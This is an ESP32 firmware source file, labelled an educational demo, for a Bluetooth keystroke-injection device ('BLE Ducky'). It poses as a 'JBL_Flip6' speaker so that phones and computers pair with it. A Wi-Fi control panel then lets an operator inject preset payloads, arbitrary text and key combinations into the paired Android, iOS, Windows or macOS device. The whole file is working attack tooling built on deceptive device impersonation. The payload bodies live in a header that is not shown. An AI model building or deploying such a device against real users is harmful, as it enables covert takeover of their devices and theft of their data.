// ESP32 BLE HID + WiFi Web Control Panel
// Educational demo: mobile security session
// Appears as audio device on both WiFi and Bluetooth

#include <BleKeyboard.h>
#include <WiFi.h>
#include <WebServer.h>
#include "payloads.h"
#include "webui.h"

// ── Identity ─────────────────────────────────────
#define DEVICE_NAME  "JBL_Flip6"
#define DEVICE_MFR   "JBL"
#define WIFI_PASS    "jblsound1"

static const IPAddress AP_IP(192, 168, 4, 1);
static const IPAddress AP_GW(192, 168, 4, 1);
static const IPAddress AP_MASK(255, 255, 255, 0);

BleKeyboard bleKeyboard(DEVICE_NAME, DEVICE_MFR, 100);
WebServer   server(80);

bool    prevBleState = false;
String  execLog      = "";
String  selectedOS   = "android";
int     g_typeDelay  = 18;   // ms between chars (tunable from UI)

// ── Helpers ───────────────────────────────────────
void addLog(const String &msg) {
    String ts = "[" + String(millis() / 1000) + "s] ";
    execLog = ts + msg + "\n" + execLog;
    if (execLog.length() > 1500) execLog = execLog.substring(0, 1500);
    Serial.println(ts + msg);
}

String jsonEscape(const String &s) {
    String out = s;
    out.replace("\\", "\\\\");
    out.replace("\"",  "\\\"");
    out.replace("\n",  "\\n");
    out.replace("\r",  "\\r");
    return "\"" + out + "\"";
}

bool requireBLE() {
    if (bleKeyboard.isConnected()) return true;
    server.send(200, "text/plain", "BLE not connected");
    return false;
}

// ── Web Handlers ──────────────────────────────────
void handleRoot()    { server.send_P(200, "text/html", WEB_UI); }

void handleStatus() {
    String json = "{";
    json += "\"ble\":"   + String(bleKeyboard.isConnected() ? "true" : "false") + ",";
    json += "\"os\":\""  + selectedOS + "\",";
    json += "\"name\":\"" DEVICE_NAME "\",";
    json += "\"speed\":" + String(g_typeDelay) + ",";
    json += "\"log\":"   + jsonEscape(execLog);
    json += "}";
    server.send(200, "application/json", json);
}

void handleSetOS() {
    if (!server.hasArg("os")) { server.send(400, "text/plain", "Missing os"); return; }
    selectedOS = server.arg("os");
    server.send(200, "text/plain", "OK");
}

void handleSetSpeed() {
    if (!server.hasArg("ms")) { server.send(400, "text/plain", "Missing ms"); return; }
    int v = server.arg("ms").toInt();
    if (v < 5)   v = 5;
    if (v > 200) v = 200;
    g_typeDelay = v;
    addLog("Type delay → " + String(v) + "ms");
    server.send(200, "text/plain", "OK");
}

void handlePayload() {
    if (!server.hasArg("id")) { server.send(400, "text/plain", "Missing id"); return; }
    if (!requireBLE()) return;

    int    id = server.arg("id").toInt();
    String os = server.hasArg("os") ? server.arg("os") : selectedOS;
    addLog("Payload " + String(id) + " → " + os);

    if      (os == "android") runAndroidPayload(id, bleKeyboard);
    else if (os == "ios")     runIOSPayload(id, bleKeyboard);
    else if (os == "windows") runWindowsPayload(id, bleKeyboard);
    else if (os == "macos")   runMacPayload(id, bleKeyboard);

    addLog("Done.");
    server.send(200, "text/plain", "OK");
}

void handleCustom() {
    if (!server.hasArg("text")) { server.send(400, "text/plain", "Missing text"); return; }
    if (!requireBLE()) return;
    String text = server.arg("text");
    addLog("Inject: \"" + (text.length() > 60 ? text.substring(0,60) + "..." : text) + "\"");
    typeSlow(bleKeyboard, text);
    server.send(200, "text/plain", "OK");
}

void handleKey() {
    if (!server.hasArg("k")) { server.send(400, "text/plain", "Missing k"); return; }
    if (!requireBLE()) return;
    String k = server.arg("k");
    uint8_t code = parseSpecialKey(k);
    if (code) {
        bleKeyboard.write(code);
        addLog("Key: " + k);
    }
    server.send(200, "text/plain", "OK");
}

void handleCombo() {
    if (!server.hasArg("k")) { server.send(400, "text/plain", "Missing k"); return; }
    if (!requireBLE()) return;

    bool ctrl  = server.hasArg("ctrl")  && server.arg("ctrl")  == "1";
    bool alt   = server.hasArg("alt")   && server.arg("alt")   == "1";
    bool shift = server.hasArg("shift") && server.arg("shift") == "1";
    bool gui   = server.hasArg("gui")   && server.arg("gui")   == "1";
    String k = server.arg("k");

    if (ctrl)  bleKeyboard.press(KEY_LEFT_CTRL);
    if (alt)   bleKeyboard.press(KEY_LEFT_ALT);
    if (shift) bleKeyboard.press(KEY_LEFT_SHIFT);
    if (gui)   bleKeyboard.press(KEY_LEFT_GUI);
    delay(60);

    uint8_t code = parseSpecialKey(k);
    if (code) bleKeyboard.press(code);
    delay(80);
    bleKeyboard.releaseAll();

    String mods = "";
    if (ctrl)  mods += "CTRL+";
    if (alt)   mods += "ALT+";
    if (shift) mods += "SHIFT+";
    if (gui)   mods += "GUI+";
    addLog("Combo: " + mods + k);

    server.send(200, "text/plain", "OK");
}

// ── Setup ─────────────────────────────────────────
void setup() {
    Serial.begin(115200);
    delay(500);
    Serial.println("\n=== ESP32 BLE Ducky ===");

    WiFi.mode(WIFI_AP);
    WiFi.softAPConfig(AP_IP, AP_GW, AP_MASK);
    WiFi.softAP(DEVICE_NAME, WIFI_PASS);
    Serial.println("WiFi AP: " DEVICE_NAME " / " WIFI_PASS);
    Serial.println("URL: http://192.168.4.1");

    server.on("/",         HTTP_GET, handleRoot);
    server.on("/status",   HTTP_GET, handleStatus);
    server.on("/setos",    HTTP_GET, handleSetOS);
    server.on("/setspeed", HTTP_GET, handleSetSpeed);
    server.on("/payload",  HTTP_GET, handlePayload);
    server.on("/custom",   HTTP_GET, handleCustom);
    server.on("/key",      HTTP_GET, handleKey);
    server.on("/combo",    HTTP_GET, handleCombo);
    server.begin();
    Serial.println("Web server on.");

    bleKeyboard.begin();
    Serial.println("BLE HID: " DEVICE_NAME);
    addLog("Ready. Pair BLE + connect WiFi.");
}

// ── Loop ──────────────────────────────────────────
void loop() {
    server.handleClient();

    bool conn = bleKeyboard.isConnected();
    if (conn != prevBleState) {
        prevBleState = conn;
        addLog(conn ? "BLE device connected" : "BLE device disconnected");
    }

    delay(3);
}
